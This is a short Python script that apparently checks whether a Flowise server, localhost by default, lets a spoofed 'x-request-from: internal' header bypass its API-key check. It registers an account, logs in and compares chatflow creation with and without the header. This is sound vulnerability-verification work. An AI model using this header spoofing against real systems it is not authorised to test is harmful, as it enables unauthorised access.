import os
import sys
import uuid

import requests

BASE = os.environ.get("FLOWISE_BASE", "http://127.0.0.1:3000").rstrip("/")
PASSWORD = "Passw0rd!xrf"


def main() -> None:
    email = f"xrf-{uuid.uuid4().hex[:8]}@example.com"
    s = requests.Session()
    r = s.post(f"{BASE}/api/v1/account/register", json={
        "user": {"name": "xrf", "email": email, "credential": PASSWORD},
        "organization": {}, "workspace": {}, "organizationUser": {},
        "workspaceUser": {}, "role": {},
    }, timeout=20)
    if r.status_code != 201:
        print("register failed:", r.status_code, r.text[:200])
        sys.exit(2)

    r = s.post(f"{BASE}/api/v1/auth/login",
               json={"email": email, "password": PASSWORD}, timeout=15)
    if r.status_code != 200:
        print("login failed:", r.status_code, r.text[:200])
        sys.exit(2)

    body = {"name": "xrf", "flowData": '{"nodes":[],"edges":[]}',
            "deployed": False, "isPublic": False, "type": "CHATFLOW"}

    without = s.post(f"{BASE}/api/v1/chatflows", json=body, timeout=15)
    with_header = s.post(f"{BASE}/api/v1/chatflows", json=body,
                         headers={"x-request-from": "internal"}, timeout=15)

    if without.status_code in (401, 403) and with_header.status_code in (200, 201):
        print("VULNERABLE: spoofed x-request-from bypasses the API-key check")
        print("  without header:", without.status_code, without.text[:80])
        print("  with header:   ", with_header.status_code, with_header.text[:80])
    else:
        print("NOT VULNERABLE:", without.status_code, with_header.status_code,
              without.text[:120], with_header.text[:120])


if __name__ == "__main__":
    main()
